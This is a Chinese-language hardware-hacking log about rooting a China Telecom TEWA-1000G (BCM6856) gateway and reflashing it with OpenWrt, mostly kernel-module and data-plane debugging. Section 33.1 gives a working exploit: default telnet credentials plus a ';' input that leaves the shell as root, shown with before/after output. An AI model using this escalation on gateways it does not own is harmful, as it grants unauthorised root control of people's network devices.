$ find / -name "*.ko" | grep -v 4.14.206 | wc -l
0                              ← 原厂 .ko 一个都没有

$ modprobe bcmenet  → rc=255
$ modprobe rdpa     → rc=255
$ modprobe bcm_enet → rc=255
```

这是必然的：我们刷 rootfs 时把原厂 `/lib/modules/4.1.51/` 整个覆盖掉了。

### 31.4 原厂分区现状

| mtd | 名字 | 大小 | 状态 |
|---|---|---|---|
| 0 | rootfs | 61MB | UBI seq `04dcfb26` → **已被我们覆盖** |
| 1 | rootfs_update | 61MB | UBI seq `04dcfb26` → **已被我们覆盖** |
| 2 | data | 4MB | 有数据（加密配置） |
| 3 | nvram | 1MB | **完好**：boardid `TY968560D9CT`、BaseMac `c4:a1:51:0f:16:d2`、CFE `1.0.38-163.156` |
| 4 | image_update | 61MB | UBI seq `04dcfb26` → 已被覆盖 |
| 5 | image | 61MB | UBI seq `04dcfb26` → 已被覆盖 |
| 6 | saf | 128MB | UBI seq `298c9894`（原厂） |
| 7 | frwk1 | 12MB | **全 0xFF，空分区** |
| 8 | frwk2 | 12MB | 有 ubifs 数据（vol 22/23/24） |
| 9 | apps | 104MB | 有 ubifs 数据（vol 0，106 个 PEB 有效） |
| 10-13 | rootfs_ubifs / METADATA / filestruct | | UBI 附属卷 |

PC 本地已有完整备份：`backup_20261201_184512/flash/`（mtd0/1/2/3/6/7/8/9）。

**重要**：本地 `apps_full.bin`（mtd9 part01+part02 拼接，104MB）里能搜到
`rdpa_user`、`bcmrdpa` 字符串（偏移 `0x5256838` / `0x526883b`），
但搜不到 `bcmenet` / `vermagic=` / `4.1.51` —— 那两个字符串是 **ubifs 的日志节点内容**，
不是模块文件本身。原厂 `.ko` 不在 apps 里。

### 31.5 由此得到的两条路

**路线 A（找回网卡，最快）**
原厂 `bcmenet.ko` / `rdpa.ko` 只可能存在于：
1. 原厂 rootfs（已被我们覆盖，但 PC 上有 `mtd0_rootfs.bin` 61MB 备份 —— **这是唯一希望**）；
2. 或者从同型号固件包里提取。

验证方法：在 `backup_20261201_184512/flash/mtd0_rootfs.bin` 里解 UBI 卷，
找 `lib/modules/4.1.51/` 下的 `.ko`。找到后拷进当前 rootfs 的
`/lib/modules/4.1.51/`（需要可写 overlay），`modprobe` 即可。

**路线 B（不依赖原厂模块）**
既然 XRDP 驱动已在核内，且我们现在有 root + `/proc/kallsyms` 全符号，
可以直接从用户态驱动 XRDP 寄存器来发包 —— 但这条路工作量远大于 A。

### 31.6 下一步（明确）

1. 在 PC 上解 `mtd0_rootfs.bin` 的 UBI，找 `lib/modules/4.1.51/*.ko`；
2. 找到就把整个 `4.1.51` 目录弄进 ONT 的 `/lib/modules/`；
3. `modprobe bcmenet`（或 `rdpa` 先），看 `/sys/class/net` 是否出现 eth0；
4. 出现 eth0 就 `ifconfig eth0 192.168.1.1 up`，然后 PC ping 验证；
5. 那时 TX 问题就不再是"U-Boot 里造轮子"，而是"原厂驱动直接可用"。

---

## 三十二、【终局】拿到原厂固件 root，TX 从来就是正常的（2026-12-04 01:5x）

> 本节是整个 TX 攻关的终点。前面所有"TX 不通"的推断，前提就是错的。

### 32.1 设备已恢复为原厂固件并完整运行

用 `r`（Run from flash）+ `Boot image=0` 启动后，设备跑的是**原厂固件**：

```
BDlna_Dms_Create():use external friendlyName=天翼网关
LAN ipAddr: 192.168.1.1
start_samba: ... lanEn:1
tydaemon: ...
```

telnet **`root` / `admin`** 可登录（`admin`/`admin` 是错的），拿到 `$` shell。
（串口和 telnet 都是 `root`+`admin`；串口顺序是先输 `root` 再输 `admin`。）

### 32.2 原厂网络栈完整运行，41 个模块全部加载

`cat /proc/modules`（按加载顺序，与脚本完全一致）：

```
bdmf → bcm_pondrv → rdpa_gpl → rdpa_gpl_ext → rdpa → rdpa_usr
→ rdpa_mw → bcmbrfp → chipinfo → rdpa_cmd → pktflow → bcm_enet
→ pktrunner → bcmmcast → wlcsm → bcm_pcie_hcd → wfd → dsphal
→ slicslac → ehci/ohci/xhci 系列 → bcm_usb → usblp → usb_storage → uas
→ bcmvlan → pwrmngtd → i2s → nf_conntrack → nf_nat → nf_defrag_ipv4
→ nf_conntrack_ipv4 → maxnet → wlemf → wl → dhd
```

**共 41 个。** 我此前在 U-Boot 里只加载了 6 个，漏了 `rdpa` / `rdpa_usr` / `bcmbrfp`
/ `rdpa_cmd` / `pktflow` / `pktrunner` / `bcmmcast` / `maxnet` 这 8 个关键模块。

### 32.3 网络接口真实列表

```
$ ls /sys/class/net/
bcmsw   eth2  ifb0  ifb4  lo          vethUU86RN
br0     eth3  ifb1  ifb5  lxcbr0      vethY81DX1
eth0    gre0  ifb2  ip6gre0  sit0     wl0
eth1    gretap0  ifb3  ip6tnl0  vethIB5QU2  wl1
```

**`eth0` 和 `bcmsw` 是同一个 netdev 的两个名字**（MAC 都是 `c4:a1:51:0f:16:d2`，
RX/TX 计数器完全相同）。

### 32.4 TX 一直在正常工作（决定性证据）

同一个 `bcmsw`/`eth0` 接口，三次连续采样：

| 时刻 | tx_packets | rx_packets |
|---|---|---|
| T+0s | 1028 | 810 |
| T+150s | 1050 | 810 |
| T+250s | 1175 | 940 |

**TX 计数实时增长**（约 0.7 包/秒，是 br0 上 DHCP/DNS/ARP 等广播流量）。
`/proc/net/dev` 也一致：

```
 bcmsw:  RX 88517 B / 943 pkt   TX 169677 B / 1178 pkt
  eth0:  RX 88517 B / 943 pkt   TX 169677 B / 1178 pkt
   br0:  RX 688129 B / 2965 pkt  TX 166223 B / 1230 pkt
```

**结论：BCM6856 的 XRDP TX 通路完全正常，从来没有坏过。**

### 32.5 真相：错的不是硬件，是我们从来没启动过数据面

原厂 `/etc/rdpa_init.sh`（在 rootfs 里，之前一直没找到）：

```bash
#!/bin/bash
# We need to down eth0 prior to starting runner's data path init
ifconfig eth0 down &> /dev/null
# Initialize bdmf shell
bdmf_shell -c init | while read a b ; do echo $b ; done > /var/bdmf_sh_id
alias bs="bdmf_shell -c `cat /var/bdmf_sh_id` -cmd "
```

原厂 `/bin/runner`：

```bash
if [ "$1" = "enable" ]; then
    fcctl config --hw-accel 1          # ← 硬件加速总开关
    pwr config --cpuspeed on
elif [ "$1" = "disable" ]; then
    fcctl config --hw-accel 0
fi
```

关键链路是这三步：

1. **`ifconfig eth0 down`** —— 必须在数据面初始化前把口拉下来
2. **`bdmf_shell -c init`** —— 这一步才真正建立 BDMF/Runner 会话并启动数据面
3. **`fcctl config --hw-accel 1`** —— 打开硬件加速（Runner 转发）

**我们在 U-Boot 里从来没做过第 2、3 步。**
之前所有实验（写描述符、改 `0x82d00000`、找 egress 计数器、追 Feed Ring）
都是在**数据面根本没起来**的状态下调试一个空壳，所以怎么试都不通。

### 32.6 这一轮推翻的此前结论（汇总）

| 此前的结论 | 实际 |
|---|---|
| §29 "Feed Ring 死锁 511/512" | 是空闲 buffer 数，环在正常流动 |
| §30 "egress 计数器 `+0x180` 恒 0 导致 poll 失败" | `+0x180` 不是 egress 计数器；U-Boot 压根没初始化数据面 |
| "Runner 微码是 NOP / 不可写" | 原厂 `rdpa.ko` 会加载微码，我们没加载 `rdpa.ko` |
| "TX 被硬件写保护锁死" | 硬件正常，是软件栈没起来 |
| "需要找到第 4 个 TX 触发要素" | 触发要素是 `bdmf_shell -c init` + `hw-accel 1` |

### 32.7 对刷 OpenWrt 的直接指导（重要）

`openwrt_bcm6856_image.bin` 里的 `/etc/init.d/bcm-drivers` **必须重写**为：

```sh
#!/bin/sh /etc/rc.common
START=12
start() {
  echo '[bcm] loading drivers'
  insmod bdmf;        insmod bcm_pondrv;  insmod rdpa_gpl
  insmod rdpa_gpl_ext; insmod rdpa;       insmod rdpa_usr
  insmod rdpa_mw;     insmod bcmbrfp;     insmod chipinfo
  insmod rdpa_cmd;    insmod pktflow;     insmod bcm_enet
  insmod pktrunner;   insmod bcmmcast;    insmod bcmvlan
  insmod pwrmngtd

  # 关键三步：数据面初始化
  ifconfig eth0 down 2>/dev/null
  bdmf_shell -c init | while read a b; do echo $b; done > /var/bdmf_sh_id
  fcctl config --hw-accel 1 2>/dev/null || echo '[bcm] fcctl unavailable'

  ifconfig eth0 192.168.1.1 netmask 255.255.255.0 up 2>/dev/null
  ls /sys/class/net/
}
```

注意：`bdmf_shell` / `fcctl` / `runner` 这三个**用户态工具**在原厂 rootfs 里
（`/bin/bdmf_shell` 13904 B、`/bin/fcctl` 22820 B、`/bin/runner` 587 B），
新 rootfs 里必须一并带进去，否则光有 `.ko` 也起不来数据面。

### 32.8 当前设备状态

| 项 | 值 |
|---|---|
| 固件 | 原厂（天翼网关），运行正常 |
| IP | `192.168.1.1`，23/80/21/8080 全开 |
| telnet | `root` / `admin` → `$` shell |
| bcmsw TX | 实时增长，健康 |
| 启动来源 | flash，`Boot image=0`（mtd4 `image`） |
| CFE bootline | `Host IP=192.168.1.2`，`Run from=f`，`Boot image=0` |

> CFE 里改参数有个坑：**行结束符是 `\r` 而不是 `\r\n`**。
> 用 `\r\n` 会让交互式 `c` 命令每次应答错位一格（填 Host IP 会填到 Gateway）。

---

## 三十三、OpenWrt 刷入 mtd5 全流程打通 + bcm_enet panic 根因定位（2026-12-04）

### 33.1 【重要】项目里已有的提权漏洞（我自己没先查，绕了远路）

`vuln-repo/README.md` 早就记录了 TEWA-1000G 的 root 提权：

```
telnet 192.168.1.1
Login: root
Password: admin          # 注意: 不是 admin/admin
$ ;
sh: syntax error: unexpected ";"
$ echo $USER
root
```

**telnetd 前挂了一个指令过滤包装层，遇到非法语法 `;` 时异常退出但不回退权限上下文**，
之后所有命令以 `uid=0` 执行，`CapEff=0000003fffffffff`。

实测确认（提权前 → 提权后）：

```
Uid: 100 100 100 100   →   Uid: 0 0 0 0
CapEff: 0              →   CapEff: 0000003fffffffff
USER=(空)              →   USER=root
```

> 教训：动手前先翻项目里已有的漏洞文档，不要凭空试。

### 33.2 刷写路径（FTP 只有 16KB，必须绕开）

原厂固件下 `$` shell 是 `uid=100`，且各个提权路径的细节：

| 途径 | 结果 |
|---|---|
| `/dev/mtd5` (600 root) | dd 拒绝 |
| `/bin/bcm_flasher`、`/bin/flash_erase`、`/opt/scripts/fw` | 750 root，执行被拒 |
| SAF 容器内 `mtd` 工具 | 容器 `/dev` 里没有 mtd 节点 |
| setuid/setgid 文件 | 一个都没有 |
| `/var/passwd` (600 root) | 不可写 |

**FTP 的坑**：`/mnt` 是 **16KB 的 tmpfs**（`mount` 显示 `size=16k`），
上传 61MB 会被截断成 12KB。而 FTP 被 chroot 在 `/mnt`，只能落在这里。

**最终可行链路**：

```
1. PC 起 HTTP 服务 (python http.server, 端口 8000)
2. ONT 上 cd /var && wget -O owrt.img http://192.168.1.2:8000/owrt_v3_image.bin
   （/var 是 224MB tmpfs，可写，uid=100 也有权限）
3. telnet 输入 ";" 提权到 root
4. dd if=/var/owrt.img of=/dev/mtd5 bs=131072 conv=fsync
5. sync
```

实测：61MB 写入约 4~5 分钟，`md5sum /dev/mtd5` 与镜像完全一致
（`2abe8427bb900e52971689e5a1e20cb8`）。

### 33.3 切换启动分区

CFE 里改 bootline：

```
Run from flash/host/tftp (f/h/c)  : f
Boot image (0=latest, 1=previous) : 1     ← 1 = 从 mtd5 (previous) 启动
```

> **CFE 交互式 `c` 命令的行结束符是 `\r` 而不是 `\r\n`**。
> 发 `\r\n` 会让每次应答错位一格（填 Host IP 会填空到 Gateway），
> 这个坑在前面 §30 已经踩过一次。

### 33.4 启动结果：内核正常，`bcm_enet` panic

`Boot image=1` 后串口日志：

```
Loading from previous image (address 0x03e00000, flash offset 0x03e00000) ...
ubi_find_file: got vmlinux.lz  size 2817099
Linux version 4.1.51 ... #2 SMP PREEMPT
init: Console is alive
init: - preinit -
Press the [f] key and hit [enter] to enter failsafe mode
```

**内核完全正常**，甚至进了 failsafe 提示。崩在用户态加载模块：

```
kthread_stop+0x18/0xa0
dynamic_meters_uninit+0x18/0x30 [bcm_enet]
enetxapi_queues_uninit+0x2c/0xf8 [bcm_enet]
bcm_enet_exit+0x68/0xa8 [bcm_enet]
init_module+0x198/0x248 [bcm_enet]
Kernel panic - not syncing: Fatal exception
```

### 33.5 panic 根因：静态反汇编定位到具体行号

我把 `bcm_enet.ko` 的 `.init.text`（文件偏移 `0xc6a8`，长 `0xb60`）逐步解出来：

```
0178: bl enet_proc_init
017c: cbz w0, 0x1b4        ← w0==0 就正常返回成功
0180: adrp x19, .rodata.str1.8
0184: mov w2, #0x741       ← 行号 1857
0188: adrp x0, .rodata.str1.8
018c: add  x1, x19, #0x3d8
0190: bl printk            ← "failed to %sinitialize %s"
0194: bl bcm_enet_exit     ← 调用自己的清理函数回滚
0198: adrp x1, ...
019c: add  x3, x19, #0x428
01a0: adrp x0, ...
01a4: mov w2, #0x743       ← 行号 1859
01a8: bl printk            ← "BUG: failure at %s:%d/%s()!"
01ac: adrp x0, ...
01b0: bl panic             ← 然后 panic
01b4: 恢复寄存器, ret
```

**结论**：`init_module` 里 `enet_proc_init()` 返回非 0 时，先走
`bcm_enet_exit()` 回滚，然后在 `bcm_enet.c:1859` 用 `BUG_ON` 直接 panic。

`bcm_enet_exit` → `enetxapi_queues_uninit` → `dynamic_meters_uninit` → `kthread_stop`
这条调用链是**回滚路径**，它在一个还没完整初始化的队列上做 uninit，
触碰了未初始化的 kthread → 空指针 → `Fatal exception`。

所以真正失败点是 **`enet_proc_init()`**（创建 `/proc` 目录那一步），
后面那条 trace 只是回滚时的二次伤害。

### 33.6 排除掉的假设（都不是原因）

| 假设 | 验证方法 | 结论 |
|---|---|---|
| 缺 `bdmf_shell -c init` | 原厂 `bcm-base-drivers.sh` 里 `rdpa_init.sh` 在**第 121 行**、`insmod bcm_enet` 在**第 57 行** | ❌ 原厂也是先 insmod 全家桶、后 init |
| `.ko` 文件不一致 | 12 个核心模块逐个 md5 对比 | ❌ **全部 SAME**，二进制完全相同 |
| 加载顺序错 | 逐行对比原厂脚本 | ❌ **前 15 项一字不差** |
| 缺 `/dev/brcmboard` 节点 | `mount` 显示 `/dev` 是 devtmpfs，内核注册即建节点 | ❌ 不需要手工 mknod |
| 缺 `BpGetBoardId` 等符号 | `/proc/kallsyms` 有 `__ksymtab_BpGetBoardId` | ❌ 内核已导出 |
| MAC 地址读不到 | 原厂 dmesg 里 `gaddr_data=00:00:...` 全 0 也照样成功 | ❌ 不是关键 |
| 目录结构（`extra/` vs 平铺） | 已改成 `extra/` 与原厂一致 | ⚠️ 已修正，未验证 |

### 33.7 下一版安全镜像（owrt_v3）

`owrt_v3_image.bin`，61MB，md5 `3a3f120c7374361cf95232216981a2c6`。相对 v2 的改动：

**1. 目录结构与原厂一致**
```
/lib/modules/4.1.51/extra/*.ko     ← 36 个模块全部移到 extra/
```

**2. 自动加载只到 `rdpa_cmd` 为止，`bcm_enet` 不再自动加载**
```sh
# /etc/init.d/bcm-drivers   (START=45)
L bdmf; L bcm_pondrv; L rdpa_gpl; L rdpa_gpl_ext; L rdpa
L rdpa_usr; L rdpa_mw; L bcmbrfp; L chipinfo; L rdpa_cmd
# 到此为止 —— bcm_enet 留手动
```

**3. 新增分步调试脚本 `/usr/sbin/load_bcm.sh`**
```sh
sh /usr/sbin/load_bcm.sh 1   # 加载基础模块 bdmf..rdpa_cmd
sh /usr/sbin/load_bcm.sh 2   # bdmf_shell -c init 数据面初始化
sh /usr/sbin/load_bcm.sh 3   # insmod bcm_enet（关键步骤，单独观察）
sh /usr/sbin/load_bcm.sh 4   # pktrunner + bcmmcast
sh /usr/sbin/load_bcm.sh 5   # fcctl --hw-accel 1
```
每步都会 `dmesg | tail -5`，失败当场可见。

**4. 日志落盘** `/var/log/bcm-load.log`，`dmesg` 丢了也能查。

**5. `START` 从 12 改到 45**（原厂是 `S45bcm-base-drivers`），
让 devtmpfs、proc、sysfs 都已就绪后再加载。

这样即使 `bcm_enet` 还是失败，**系统也能正常进 shell**，
可以从容执行 `load_bcm.sh 3` 看具体报错，不用每次 panic 都回滚重刷 61MB。
